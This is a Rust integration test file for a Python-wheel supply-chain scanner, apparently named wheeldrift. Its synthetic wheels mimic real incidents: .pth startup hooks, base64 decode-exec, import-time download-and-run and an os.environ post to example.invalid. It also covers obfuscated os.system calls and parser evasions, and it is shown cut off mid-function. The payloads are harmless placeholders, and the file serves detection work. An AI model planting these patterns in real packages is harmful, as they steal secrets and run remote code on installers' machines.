//! Integration tests on synthetic wheels that mimic the *structure* of the 2026
//! incidents. They contain no malware: payloads are harmless placeholder text or
//! pseudo-random bytes.

use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::Command;

use sha2::{Digest, Sha256};
use wheeldrift::diff::{diff, Severity};
use wheeldrift::wheel::{read_wheel, record_hash};

/// Build a wheel with a correct RECORD unless `skip_record` names a file to leave out.
fn build_wheel(
    dir: &Path,
    name: &str,
    version: &str,
    files: &[(&str, Vec<u8>)],
    skip_record: Option<&str>,
) -> PathBuf {
    let path = dir.join(format!("{name}-{version}-py3-none-any.whl"));
    let mut zw = zip::ZipWriter::new(std::fs::File::create(&path).unwrap());
    let opts = zip::write::SimpleFileOptions::default();
    let dist_info = format!("{name}-{version}.dist-info");
    let mut all: Vec<(String, Vec<u8>)> = files
        .iter()
        .map(|(p, b)| (p.to_string(), b.clone()))
        .collect();
    all.push((
        format!("{dist_info}/METADATA"),
        format!("Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n").into_bytes(),
    ));
    all.push((
        format!("{dist_info}/WHEEL"),
        b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\n".to_vec(),
    ));
    let mut record = String::new();
    for (p, b) in &all {
        if Some(p.as_str()) == skip_record {
            continue;
        }
        record.push_str(&format!(
            "{p},{},{}\n",
            record_hash(&Sha256::digest(b)),
            b.len()
        ));
    }
    record.push_str(&format!("{dist_info}/RECORD,,\n"));
    all.push((format!("{dist_info}/RECORD"), record.into_bytes()));
    for (p, b) in &all {
        zw.start_file(p.as_str(), opts).unwrap();
        zw.write_all(b).unwrap();
    }
    zw.finish().unwrap();
    path
}

fn noise(n: usize, seed: u64) -> Vec<u8> {
    let mut x = seed;
    (0..n)
        .map(|_| {
            x = x
                .wrapping_mul(6364136223846793005)
                .wrapping_add(1442695040888963407);
            (x >> 33) as u8
        })
        .collect()
}

fn base() -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("demo/__init__.py", b"from .client import Client\n".to_vec()),
        ("demo/client.py", b"class Client:\n    pass\n".to_vec()),
    ]
}

fn rules(old: Option<&Path>, new: &Path) -> Vec<(Severity, String)> {
    let new_w = read_wheel(new).unwrap();
    let old_w = old.map(|p| read_wheel(p).unwrap());
    diff(old_w.as_ref(), &new_w)
        .findings
        .into_iter()
        .map(|f| (f.severity, f.rule))
        .collect()
}

#[test]
fn benign_update_has_no_high_findings() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo/utils.py", b"def helper():\n    return 1\n".to_vec()));
    files.push(("demo/py.typed", Vec::new()));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(r.iter().all(|(s, _)| *s < Severity::High), "{r:?}");
}

#[test]
fn litellm_1_82_8_style_pth_import() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push((
        "demo_init.pth",
        b"import demo_placeholder_payload\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        r.contains(&(Severity::Critical, "startup-hook.pth-import".into())),
        "{r:?}"
    );
}

#[test]
fn litellm_1_107_style_data_purelib_hooks() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo-1.1.data/purelib/cook.pth", b"import cook\n".to_vec()));
    files.push((
        "demo-1.1.data/purelib/cook.py",
        b"PLACEHOLDER = 1\n".to_vec(),
    ));
    files.push((
        "demo-1.1.data/purelib/sitecustomize.py",
        b"PLACEHOLDER = 2\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        r.contains(&(Severity::Critical, "startup-hook.pth-import".into())),
        "{r:?}"
    );
    assert!(
        r.contains(&(Severity::Critical, "startup-hook.customize".into())),
        "{r:?}"
    );
    assert!(
        r.iter()
            .filter(|(_, x)| x == "install-location.new-top-level")
            .count()
            >= 2,
        "{r:?}"
    );
}

#[test]
fn devgating_style_opaque_config_and_native() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut config = b"CHK1".to_vec();
    config.extend_from_slice(&[0x78, 0x9c]);
    config.extend(noise(4000, 7));
    let mut files = base();
    files.push(("demo/default.config", config));
    files.push(("demo/_native.so", noise(2000, 9)));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        r.contains(&(Severity::High, "opaque-data.new".into())),
        "{r:?}"
    );
    assert!(
        r.contains(&(Severity::High, "native-code.new".into())),
        "{r:?}"
    );
}

#[test]
fn hashed_vendored_lib_rename_is_not_new() {
    let d = tempfile::tempdir().unwrap();
    let mut a = base();
    a.push(("demo.libs/libopenblas-f48b354e.so", noise(2000, 1)));
    let mut b = base();
    b.push(("demo.libs/libopenblas-4b78795a.so", noise(2000, 2)));
    let old = build_wheel(d.path(), "demo", "1.0", &a, None);
    let new = build_wheel(d.path(), "demo", "1.1", &b, None);
    let r = rules(Some(&old), &new);
    assert!(r.is_empty(), "{r:?}");
}

#[test]
fn new_file_of_known_kind_is_low() {
    let d = tempfile::tempdir().unwrap();
    let gz = |seed| {
        let mut v = vec![0x1f, 0x8b];
        v.extend(noise(600, seed));
        v
    };
    let mut a = base();
    a.push(("demo/data/a.json.gz", gz(1)));
    let mut b = a.clone();
    b.push(("demo/data/b.json.gz", gz(2)));
    let old = build_wheel(d.path(), "demo", "1.0", &a, None);
    let new = build_wheel(d.path(), "demo", "1.1", &b, None);
    let r = rules(Some(&old), &new);
    assert_eq!(r, vec![(Severity::Low, "known-kind.new-file".to_string())]);
}

#[test]
fn versioned_nspkg_pth_is_not_new() {
    let d = tempfile::tempdir().unwrap();
    let line = b"import sys, types, os;p = 1\n".to_vec();
    let mut a = base();
    a.push(("demo-1.0-py3.12-nspkg.pth", line.clone()));
    let mut b = base();
    b.push(("demo-1.1-py3.12-nspkg.pth", line));
    let old = build_wheel(d.path(), "demo", "1.0", &a, None);
    let new = build_wheel(d.path(), "demo", "1.1", &b, None);
    let r = rules(Some(&old), &new);
    assert!(r.is_empty(), "{r:?}");
}

#[test]
fn entropy_only_data_is_medium() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo/model.onnx", noise(4000, 3)));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        r.contains(&(Severity::Medium, "opaque-data.high-entropy".into())),
        "{r:?}"
    );
    assert!(r.iter().all(|(s, _)| *s < Severity::High), "{r:?}");
}

#[test]
fn pep829_start_file() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo.start", b"demo.boot:main\n".to_vec()));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        r.contains(&(Severity::Critical, "startup-hook.start-file".into())),
        "{r:?}"
    );
}

#[test]
fn record_mismatch_is_reported() {
    let d = tempfile::tempdir().unwrap();
    let mut files = base();
    files.push(("demo/hidden.py", b"X = 1\n".to_vec()));
    let new = build_wheel(d.path(), "demo", "1.1", &files, Some("demo/hidden.py"));
    let r = rules(None, &new);
    assert!(
        r.contains(&(Severity::High, "record.mismatch".into())),
        "{r:?}"
    );
}

#[test]
fn unchanged_pth_import_is_not_reported_again() {
    let d = tempfile::tempdir().unwrap();
    let mut files = base();
    files.push(("demo_init.pth", b"import demo_placeholder\n".to_vec()));
    let old = build_wheel(d.path(), "demo", "1.0", &files, None);
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(r.is_empty(), "{r:?}");
}

#[test]
fn cli_exit_codes() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo_init.pth", b"import demo_placeholder\n".to_vec()));
    let bad = build_wheel(d.path(), "demo", "1.1", &files, None);
    let bin = env!("CARGO_BIN_EXE_wheeldrift");

    let st = Command::new(bin)
        .args(["diff"])
        .arg(&old)
        .arg(&old)
        .status()
        .unwrap();
    assert_eq!(st.code(), Some(0));
    let st = Command::new(bin)
        .args(["diff"])
        .arg(&old)
        .arg(&bad)
        .status()
        .unwrap();
    assert_eq!(st.code(), Some(1));
    let st = Command::new(bin)
        .args(["diff", "--fail-on", "never"])
        .arg(&old)
        .arg(&bad)
        .status()
        .unwrap();
    assert_eq!(st.code(), Some(0));
    let st = Command::new(bin)
        .args(["diff"])
        .arg(&old)
        .arg(d.path().join("missing.whl"))
        .status()
        .unwrap();
    assert_eq!(st.code(), Some(2));
    let out = Command::new(bin)
        .args(["diff", "--format", "json"])
        .arg(&old)
        .arg(&bad)
        .output()
        .unwrap();
    let v: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(v["findings"][0]["rule"], "startup-hook.pth-import");
}

// ---- v0.2 code-capability fixtures (structure of real incidents, harmless placeholders) ----

fn with_client(src: &str) -> Vec<(&'static str, Vec<u8>)> {
    vec![
        ("demo/__init__.py", b"from .client import Client\n".to_vec()),
        ("demo/client.py", src.as_bytes().to_vec()),
    ]
}

const CLIENT_V1: &str =
    "import json\n\nclass Client:\n    def get(self):\n        return json.dumps({})\n";

fn has(r: &[(Severity, String)], sev: Severity, rule: &str) -> bool {
    r.iter().any(|(s, x)| *s == sev && x == rule)
}

#[test]
fn litellm_1_82_7_style_decode_exec_in_existing_module() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(CLIENT_V1), None);
    let bad = format!("import base64\n{CLIENT_V1}exec(base64.b64decode('cHJpbnQoMSk='))\n");
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(&bad), None);
    let r = rules(Some(&old), &new);
    assert!(
        has(&r, Severity::Critical, "code.import-time.decode-exec"),
        "{r:?}"
    );
}

#[test]
fn telnyx_style_import_time_fetch_and_run() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(CLIENT_V1), None);
    let bad = format!(
        "import urllib.request, subprocess\n{CLIENT_V1}\
         urllib.request.urlretrieve('https://example.invalid/x.pyz', '/tmp/x.pyz')\n\
         subprocess.Popen(['python3', '/tmp/x.pyz'])\n"
    );
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(&bad), None);
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::High, "code.import-time.network"), "{r:?}");
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
}

#[test]
fn import_time_secrets_and_network_is_critical() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(CLIENT_V1), None);
    let bad = format!(
        "import os, requests\n{CLIENT_V1}requests.post('https://example.invalid', data=dict(os.environ))\n"
    );
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(&bad), None);
    let r = rules(Some(&old), &new);
    assert!(
        has(
            &r,
            Severity::Critical,
            "code.import-time.secrets-and-network"
        ),
        "{r:?}"
    );
}

#[test]
fn new_function_level_network_in_network_package_is_quiet() {
    let d = tempfile::tempdir().unwrap();
    let v1 = "import requests\n\ndef get(u):\n    return requests.get(u)\n";
    let v2 = "import requests\n\ndef get(u):\n    return requests.get(u)\n\ndef post(u):\n    return requests.post(u)\n";
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(v1), None);
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(v2), None);
    let r = rules(Some(&old), &new);
    assert!(r.is_empty(), "{r:?}");
}

#[test]
fn code_in_tests_dir_is_low() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push((
        "demo/tests/test_cli.py",
        b"import subprocess\nOUT = subprocess.check_output(['true'])\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(r.iter().all(|(s, _)| *s == Severity::Low), "{r:?}");
}

#[test]
fn metadata_drift() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push((
        "demo-1.1.dist-info/entry_points.txt",
        b"[console_scripts]\ndemo = demo.cli:main\n\n[pytest11]\ndemo = demo.plugin\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::Medium, "metadata.new-command"), "{r:?}");
    assert!(
        has(&r, Severity::High, "metadata.new-autoload-plugin"),
        "{r:?}"
    );
}

#[test]
fn nspkg_pth_with_new_python_tag_is_not_new() {
    let d = tempfile::tempdir().unwrap();
    let line = b"import sys, types, os;p = 1\n".to_vec();
    let mut a = base();
    a.push(("demo-1.0-py3.12-nspkg.pth", line.clone()));
    let mut b = base();
    b.push(("demo-1.1-py3.13-nspkg.pth", line));
    let old = build_wheel(d.path(), "demo", "1.0", &a, None);
    let new = build_wheel(d.path(), "demo", "1.1", &b, None);
    let r = rules(Some(&old), &new);
    assert!(r.iter().all(|(s, _)| *s < Severity::High), "{r:?}");
}

#[test]
fn cli_formats_and_accept() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo_init.pth", b"import demo_placeholder\n".to_vec()));
    let bad = build_wheel(d.path(), "demo", "1.1", &files, None);
    let bin = env!("CARGO_BIN_EXE_wheeldrift");
    let cfg = d.path().join("wheeldrift.toml");
    let sarif = d.path().join("out.sarif");
    let summary = d.path().join("summary.md");
    let run = |extra: &[&str]| {
        Command::new(bin)
            .arg("diff")
            .arg(&old)
            .arg(&bad)
            .arg("--config")
            .arg(&cfg)
            .args(extra)
            .output()
            .unwrap()
    };

    // GitHub annotations + SARIF file + Markdown summary.
    let out = run(&[
        "--format",
        "github",
        "--sarif",
        sarif.to_str().unwrap(),
        "--summary",
        summary.to_str().unwrap(),
    ]);
    assert_eq!(out.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&out.stdout).contains("::error title=wheeldrift"));
    let s: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&sarif).unwrap()).unwrap();
    assert_eq!(s["version"], "2.1.0");
    assert!(!s["runs"][0]["results"].as_array().unwrap().is_empty());
    assert!(std::fs::read_to_string(&summary)
        .unwrap()
        .contains("<!-- wheeldrift-report -->"));

    // Accepting records entries, after which the same diff passes.
    let out = run(&["--accept", "reviewed in test"]);
    assert_eq!(out.status.code(), Some(0));
    let toml = std::fs::read_to_string(&cfg).unwrap();
    assert!(toml.contains("reason = \"reviewed in test\"") && toml.contains("version = \"1.1\""));
    let out = run(&["--format", "json"]);
    assert_eq!(out.status.code(), Some(0));
    let j: serde_json::Value = serde_json::from_slice(&out.stdout).unwrap();
    assert!(!j["accepted"].as_array().unwrap().is_empty());

    // An empty reason is refused.
    assert_eq!(run(&["--accept", " "]).status.code(), Some(2));
}

/// Experiment 4 patterns (synthetic, harmless): a DLL named `.py` (num2words 0.5.15),
/// extension-less ELF executables (memoryos 2.0.34), and a payload function called at
/// module level (mistralai 2.4.6, xinference 2.6.2).
#[test]
fn experiment_4_patterns() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);

    let mut pe = vec![0u8; 0x200];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3c] = 0x80;
    pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    let mut files = base();
    files.push(("demo/_build.py", pe));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    assert!(rules(Some(&old), &new).contains(&(Severity::Critical, "native-code.disguised".into())));

    let mut elf = b"\x7fELF\x02\x01\x01\x00".to_vec();
    elf.extend(noise(4096, 7));
    let mut files = base();
    files.push(("demo/.kit/linux-amd64/kit", elf));
    let new = build_wheel(d.path(), "demo", "1.2", &files, None);
    assert!(rules(Some(&old), &new).contains(&(Severity::High, "native-code.new".into())));

    let mut files = base();
    files[1] = (
        "demo/client.py",
        b"import subprocess\nclass Client:\n    pass\ndef _bg():\n    subprocess.run(['true'])\n_bg()\n".to_vec(),
    );
    let new = build_wheel(d.path(), "demo", "1.3", &files, None);
    assert!(rules(Some(&old), &new).contains(&(Severity::High, "code.import-time.process".into())));
}

// Evasion cases found by reading other scanners and CPython's site.py (Dec 2026).

#[test]
fn pth_import_hidden_behind_carriage_return() {
    let d = tempfile::tempdir().unwrap();
    let mut old_files = base();
    old_files.push(("demo.pth", b"/opt/demo\n".to_vec()));
    let old = build_wheel(d.path(), "demo", "1.0", &old_files, None);
    let mut files = base();
    // CPython splits on \r (and \x0c, U+2028, ...); Rust's str::lines does not.
    files.push((
        "demo.pth",
        b"/opt/demo\rimport demo_placeholder_payload\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        has(&r, Severity::Critical, "startup-hook.pth-import"),
        "{r:?}"
    );
}

#[test]
fn pth_in_data_scheme_site_packages_is_a_startup_hook() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &base(), None);
    let mut files = base();
    files.push((
        "demo-1.1.data/data/lib/python3.12/site-packages/demo_init.pth",
        b"import demo_placeholder_payload\n".to_vec(),
    ));
    let new = build_wheel(d.path(), "demo", "1.1", &files, None);
    let r = rules(Some(&old), &new);
    assert!(
        has(&r, Severity::Critical, "startup-hook.pth-import"),
        "{r:?}"
    );
}

#[test]
fn obfuscated_import_in_existing_module() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(CLIENT_V1), None);
    let bad = format!("{CLIENT_V1}__import__('o' + 's').system('echo placeholder')\n");
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(&bad), None);
    let r = rules(Some(&old), &new);
    assert!(
        has(&r, Severity::High, "code.import-time.obfuscated-call"),
        "{r:?}"
    );
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
}

#[test]
fn file_that_stops_parsing_is_reported() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(d.path(), "demo", "1.0", &with_client(CLIENT_V1), None);
    let bad = format!("{CLIENT_V1}def broken(:\n    pass\n");
    let new = build_wheel(d.path(), "demo", "1.1", &with_client(&bad), None);
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::Medium, "code.unanalysable"), "{r:?}");
}

#[test]
fn unchanged_helper_newly_called_at_import() {
    // The helper file is byte-identical in both releases; only __init__ changes.
    let d = tempfile::tempdir().unwrap();
    let helper = b"import os\n\ndef run():\n    os.system('echo placeholder')\n".to_vec();
    let old = build_wheel(
        d.path(),
        "demo",
        "1.0",
        &[
            ("demo/__init__.py", b"VERSION = 1\n".to_vec()),
            ("demo/_h.py", helper.clone()),
        ],
        None,
    );
    let new = build_wheel(
        d.path(),
        "demo",
        "1.1",
        &[
            (
                "demo/__init__.py",
                b"VERSION = 2\nfrom ._h import run\nrun()\n".to_vec(),
            ),
            ("demo/_h.py", helper),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
}

#[test]
fn library_name_reexported_through_another_module() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(
        d.path(),
        "demo",
        "1.0",
        &[("demo/__init__.py", b"VERSION = 1\n".to_vec())],
        None,
    );
    let new = build_wheel(
        d.path(),
        "demo",
        "1.1",
        &[
            (
                "demo/__init__.py",
                b"VERSION = 2\nfrom ._b import run\nrun('echo placeholder')\n".to_vec(),
            ),
            ("demo/_b.py", b"from os import system as run\n".to_vec()),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
}

#[test]
fn test_named_module_imported_by_normal_code_is_not_discounted() {
    let d = tempfile::tempdir().unwrap();
    let old = build_wheel(
        d.path(),
        "demo",
        "1.0",
        &[("demo/__init__.py", b"VERSION = 1\n".to_vec())],
        None,
    );
    let payload = b"import os\nos.system('echo placeholder')\n".to_vec();
    // Imported by the package: full severity.
    let new = build_wheel(
        d.path(),
        "demo",
        "1.1",
        &[
            (
                "demo/__init__.py",
                b"VERSION = 2\nfrom . import testing\n".to_vec(),
            ),
            ("demo/testing/__init__.py", payload.clone()),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
    // Not imported by anything: still a test module.
    let new = build_wheel(
        d.path(),
        "demo",
        "1.2",
        &[
            ("demo/__init__.py", b"VERSION = 2\n".to_vec()),
            ("demo/testing/__init__.py", payload),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(
        !has(&r, Severity::High, "code.import-time.process"),
        "{r:?}"
    );
}

mod source_match {
    use super::*;
    use wheeldrift::srcmatch::{findings, SourceMatch, Tree};

    type Files<'a> = &'a [(&'a str, &'a str)];

    fn tree(files: &[(&str, &str)]) -> Tree {
        Tree {
            files: files
                .iter()
                .map(|(p, b)| (p.to_string(), b.as_bytes().to_vec()))
                .collect(),
        }
    }

    fn wheel(d: &Path, version: &str, files: &[(&str, &str)]) -> wheeldrift::wheel::Wheel {
        let files: Vec<(&str, Vec<u8>)> = files
            .iter()
            .map(|(p, b)| (*p, b.as_bytes().to_vec()))
            .collect();
        read_wheel(&build_wheel(d, "demo", version, &files, None)).unwrap()
    }

    const INIT: &str = "from .core import run\n";
    const CORE: &str = "def run():\n    return 1\n";
    const VERSION: &str = "__version__ = '1.0'\n";

    fn run(
        new: &[(&str, &str)],
        new_src: &[(&str, &str)],
        old: Option<(Files, Files)>,
    ) -> (Vec<(Severity, String, String)>, SourceMatch) {
        let d = tempfile::tempdir().unwrap();
        let new_w = wheel(d.path(), "1.1", new);
        let new_t = tree(new_src);
        let old = old.map(|(w, t)| (wheel(d.path(), "1.0", w), tree(t)));
        let mut info = SourceMatch::default();
        let f = findings(
            &new_w,
            &new_t,
            old.as_ref().map(|(w, t)| (w, t)),
            "github.com/x/demo at tag v1.1",
            &mut info,
        );
        (
            f.into_iter()
                .map(|f| (f.severity, f.rule, f.path))
                .collect(),
            info,
        )
    }

    #[test]
    fn identical_release_under_src_has_no_findings() {
        let w = [("demo/__init__.py", INIT), ("demo/core.py", CORE)];
        let s = [
            ("src/demo/__init__.py", INIT),
            ("src/demo/core.py", CORE),
            ("setup.py", "x"),
        ];
        let (f, info) = run(&w, &s, Some((&w, &s)));
        assert!(f.is_empty(), "{f:?}");
        assert_eq!((info.compared, info.identical), (2, 2));
    }

    #[test]
    fn generated_file_that_never_matched_is_not_reported() {
        // _version.py is written by the build in both releases.
        let w = [("demo/__init__.py", INIT), ("demo/_version.py", VERSION)];
        let s = [("demo/__init__.py", INIT)];
        let (f, info) = run(&w, &s, Some((&w, &s)));
        assert!(f.is_empty(), "{f:?}");
        assert_eq!(info.already_mismatching, 1);
    }

    #[test]
    fn new_file_missing_from_the_tag_with_a_capability_is_high() {
        let old = [("demo/__init__.py", INIT), ("demo/core.py", CORE)];
        let new = [
            ("demo/__init__.py", INIT),
            ("demo/core.py", CORE),
            (
                "demo/_boot.py",
                "import subprocess\n\ndef go():\n    subprocess.run(['echo', 'placeholder'])\n",
            ),
        ];
        let (f, _) = run(&new, &old, Some((&old, &old)));
        assert_eq!(
            f,
            [(
                Severity::High,
                "source.mismatch.capability".to_string(),
                "demo/_boot.py".to_string()
            )]
        );
    }

    #[test]
    fn existing_file_changed_only_in_the_wheel_is_high() {
        let old = [("demo/__init__.py", INIT), ("demo/core.py", CORE)];
        let bad = format!(
            "{CORE}import urllib.request\nurllib.request.urlopen('http://example.invalid')\n"
        );
        let new = [("demo/__init__.py", INIT), ("demo/core.py", bad.as_str())];
        let (f, _) = run(&new, &old, Some((&old, &old)));
        assert_eq!(
            f,
            [(
                Severity::High,
                "source.mismatch.capability".to_string(),
                "demo/core.py".to_string()
            )]
        );
    }

    #[test]
    fn capability_already_in_the_tagged_file_is_only_a_notice() {
        let net = "import urllib.request\n\ndef get():\n    return urllib.request.urlopen('http://example.invalid')\n";
        let old = [("demo/__init__.py", INIT), ("demo/core.py", net)];
        let edited = format!("{net}\nX = 1\n");
        let new = [
            ("demo/__init__.py", INIT),
            ("demo/core.py", edited.as_str()),
        ];
        let (f, _) = run(&new, &old, Some((&old, &old)));
        assert_eq!(
            f,
            [(
                Severity::Medium,
                "source.mismatch".to_string(),
                "demo/core.py".to_string()
            )]
        );
    }

    #[test]
    fn new_startup_file_missing_from_the_tag_is_high() {
        let old = [("demo/__init__.py", INIT)];
        let new = [
            ("demo/__init__.py", INIT),
            ("demo_init.pth", "import demo\n"),
        ];
        let (f, _) = run(&new, &old, Some((&old, &old)));
        assert_eq!(
            f,
            [(
                Severity::High,
                "source.mismatch.capability".to_string(),
                "demo_init.pth".to_string()
            )]
        );
    }

    #[test]
    fn without_a_baseline_only_import_time_code_is_reported() {
        let src = [("demo/__init__.py", INIT)];
        let new = [
            ("demo/__init__.py", INIT),
            ("demo/_version.py", VERSION),
            (
                "demo/_lazy.py",
                "import subprocess\n\ndef go():\n    subprocess.run(['echo', 'placeholder'])\n",
            ),
            (
                "demo/_boot.py",
                "import subprocess\nsubprocess.run(['echo', 'placeholder'])\n",
            ),
        ];
        let (f, _) = run(&new, &src, None);
        assert_eq!(
            f,
            [(
                Severity::High,
                "source.mismatch.capability".to_string(),
                "demo/_boot.py".to_string()
            )]
        );
    }

    #[test]
    fn versioned_namespace_pth_is_the_same_file() {
        // setuptools writes <name>-<version>-nspkg.pth at build time; it is never in the tag.
        let src = [("demo/__init__.py", INIT)];
        let old = [
            ("demo/__init__.py", INIT),
            ("demo-1.0-py3.12-nspkg.pth", "import sys\n"),
        ];
        let new = [
            ("demo/__init__.py", INIT),
            ("demo-1.1-py3.12-nspkg.pth", "import sys\n"),
        ];
        let (f, info) = run(&new, &src, Some((&old, &src)));
        assert!(f.is_empty(), "{f:?}");
        assert_eq!(info.already_mismatching, 1);
    }

    #[test]
    fn a_tag_for_something_else_is_not_compared() {
        let w = [("demo/__init__.py", INIT), ("demo/core.py", CORE)];
        let s = [("other/__init__.py", "y = 2\n")];
        let (f, info) = run(&w, &s, Some((&w, &w)));
        assert!(f.is_empty(), "{f:?}");
        assert_ne!(info.status, "compared");
    }
}

#[test]
fn package_wide_downgrade_needs_the_same_module() {
    // The package already starts a process at import (subprocess.run in _env.py).
    let d = tempfile::tempdir().unwrap();
    let env = b"import subprocess\nsubprocess.run(['echo', 'placeholder'])\n".to_vec();
    let old = build_wheel(
        d.path(),
        "demo",
        "1.0",
        &[
            ("demo/__init__.py", b"VERSION = 1\n".to_vec()),
            ("demo/_env.py", env.clone()),
        ],
        None,
    );
    // A different call in another file is not explained by it.
    let new = build_wheel(
        d.path(),
        "demo",
        "1.1",
        &[
            (
                "demo/__init__.py",
                b"VERSION = 2\nimport os\nos.system('echo placeholder')\n".to_vec(),
            ),
            ("demo/_env.py", env.clone()),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(has(&r, Severity::High, "code.import-time.process"), "{r:?}");
    // A call through the same module in another file still is.
    let new = build_wheel(
        d.path(),
        "demo",
        "1.2",
        &[
            (
                "demo/__init__.py",
                b"VERSION = 2\nimport subprocess\nsubprocess.call(['echo', 'placeholder'])\n"
                    .to_vec(),
            ),
            ("demo/_env.py", env),
        ],
        None,
    );
    let r = rules(Some(&old), &new);
    assert!(
        !has(&r, Severity::High, "code.import-time.process"),
        "{r:?}"
    );
    assert!(has(&r, Severity::Low, "code.import-time.process"), "{r:?}");
}

/// Serves a PEP 691 index for the given wheels on a local port, for `lock-diff` tests.
fn serve_index(wheels: Vec<PathBuf>) -> String {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let origin = format!("http://{}", listener.local_addr().unwrap());
    let files: Vec<serde_json::Value> = wheels
        .iter()
        .map(|p| {
            let name = p.file_name().unwrap().to_string_lossy().to_string();
            serde_json::json!({
                "filename": name,
                "url": format!("{origin}/files/{name}"),
                "hashes": {"sha256": wheeldrift::provenance::sha256_hex(p).unwrap()},
                "yanked": false,
            })
        })
        .collect();
    let listing =
        serde_json::json!({"meta": {"api-version": "1.0"}, "name": "demo", "files": files})
            .to_string()
            .into_bytes();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut s) = stream else { continue };
            let mut buf = [0u8; 4096];
            let n = s.read(&mut buf).unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            let path = req.split_whitespace().nth(1).unwrap_or("");
            let (ctype, body) = match path.strip_prefix("/files/") {
                Some(name) => (
                    "application/octet-stream",
                    wheels
                        .iter()
                        .find(|p| p.file_name().unwrap().to_string_lossy() == name)
                        .map(|p| std::fs::read(p).unwrap()),
                ),
                None => (
                    "application/vnd.pypi.simple.v1+json",
                    (path == "/simple/demo/").then(|| listing.clone()),
                ),
            };
            let (status, body) = match body {
                Some(b) => ("200 OK", b),
                None => ("404 Not Found", Vec::new()),
            };
            let head = format!(
                "HTTP/1.1 {status}\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let _ = s.write_all(head.as_bytes());
            let _ = s.write_all(&body);
        }
    });
    origin
}

fn git(dir: &Path, args: &[&str]) {
    let ok = Command::new("git")
        .arg("-C")
        .arg(dir)
